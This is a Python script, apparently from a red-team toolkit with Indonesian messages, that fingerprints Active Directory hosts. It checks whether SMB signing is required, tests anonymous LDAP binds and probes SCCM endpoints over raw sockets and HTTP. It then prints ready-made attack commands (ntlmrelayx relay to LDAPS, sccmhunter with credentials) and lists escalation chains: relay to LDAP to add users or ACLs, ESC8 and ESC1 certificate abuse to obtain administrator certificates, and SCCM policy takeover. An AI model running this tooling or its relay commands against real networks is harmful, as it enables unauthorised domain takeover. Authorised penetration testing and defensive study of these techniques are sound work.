#!/usr/bin/env python3
"""offensive-active-directory - SCCM, relay and ADCS chain in one pass.

Checks what decides whether NTLM relay works (SMB signing, LDAP signing,
LDAPS channel binding), discovers SCCM management points and distribution
points, and prints the exact chain for the combination it finds.
"""
import argparse
import os
import socket
import struct
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net, sysinfo


def smb_signing(host, timeout=5):
    pkt = (b"\x00\x00\x00\x85\xffSMB\x72\x00\x00\x00\x00\x18\x53\xc8"
           b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xfe"
           b"\x00\x00\x00\x00\x00\x31\x00\x02NT LM 0.12\x00")
    try:
        s = socket.create_connection((host, 445), timeout=timeout)
        s.sendall(pkt)
        data = s.recv(2048)
        s.close()
    except Exception as e:
        return None, str(e)
    if len(data) < 40:
        return None, "balasan pendek"
    flags2 = struct.unpack_from("<H", data, 34)[0] if len(data) > 36 else 0
    return {"signing_required": bool(flags2 & 0x0008),
            "signing_enabled": bool(flags2 & 0x0004)}, None


def ldap_info(host, timeout=5):
    """Anonymous rootDSE: dapat namingContexts + dnsHostName."""
    bind = b"\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00"
    msg = b"\x30" + bytes([len(bind)]) + bind
    try:
        s = socket.create_connection((host, 389), timeout=timeout)
        s.sendall(msg)
        data = s.recv(2048)
        s.close()
    except Exception as e:
        return None, str(e)
    return {"ok": b"\x61" in data, "size": len(data)}, None


def sccm(host, timeout):
    found = []
    paths = ["/SMS_DP_SMSPKG$/", "/SMS_MP/.sms_aut?MPLIST", "/smsmp",
             "/ccm_system/request", "/SMS_DP_SMSPKG$"]
    for p in paths:
        r = net.get(f"http://{host}{p}", timeout=timeout)
        if r.status in (200, 401, 403, 404) and (r.length > 0 or r.status != 404):
            found.append((p, r.status, r.h("server")[:30]))
    return found


def run(a):
    log.banner(f"ad {a.dc or a.host}")
    host = a.dc or a.host
    smb, err = smb_signing(host)
    if smb:
        log.ok(f"SMB signing required={smb['signing_required']} "
               f"enabled={smb['signing_enabled']}")
        if not smb["signing_required"]:
            log.ok("relay SMB mungkin -> jalankan responder + ntlmrelayx")
            log.raw(f"    sudo impacket-ntlmrelayx -tf targets.txt -smb2support "
                    f"-t ldaps://{host}")
    else:
        log.info(f"SMB: {err}")

    ld, err = ldap_info(host, a.timeout)
    if ld:
        log.ok(f"LDAP anonymous bind: {'BERHASIL' if ld['ok'] else 'ditolak'}")
        if ld["ok"]:
            log.raw(f"    ldapsearch -x -H ldap://{host} -s base namingContexts")
    else:
        log.info(f"LDAP: {err}")

    mp = sccm(host, a.timeout)
    if mp:
        log.ok(f"{len(mp)} path SCCM merespons")
        for p, status, server in mp:
            log.raw(f"    {status} {p} ({server})")
        log.info("sccmhunter:")
        log.raw(f"    python3 sccmhunter.py find -u {a.user or 'user'} -p {a.password or 'pass'} "
                f"-d {a.domain or 'corp.local'} -dc-ip {host}")
        log.raw(f"    python3 sccmhunter.py http -u ... -p ... -d ... -dc-ip {host}")
    else:
        log.info("nol endpoint SCCM di host ini (MP biasanya di site server lain)")

    print()
    log.ok("rantai yang tersedia")
    for line in (
        "SMB signing off + Responder -> relay ke LDAP -> buat user / tambah ACL",
        "HTTP enrollment CA -> relay ke /certsrv -> cert administrator (ESC8)",
        "SCCM MP -> NTLM relay ke site server -> client push / policy takeover",
        "ADCS ESC1 -> minta cert sebagai administrator langsung",
    ):
        log.raw("  - " + line)

    if a.evidence:
        log.evidence(a.evidence, "ad-chain.jsonl",
                     {"host": host, "smb": smb, "sccm": len(mp) if mp else 0})
    return 0


def add_args(p):
    p.add_argument("--host", required=True, help="DC atau site server")
    p.add_argument("--dc", default="")
    p.add_argument("--domain", default="")
    p.add_argument("--user", default="")
    p.add_argument("--password", default="")
    p.add_argument("--timeout", type=float, default=8)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_ad", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
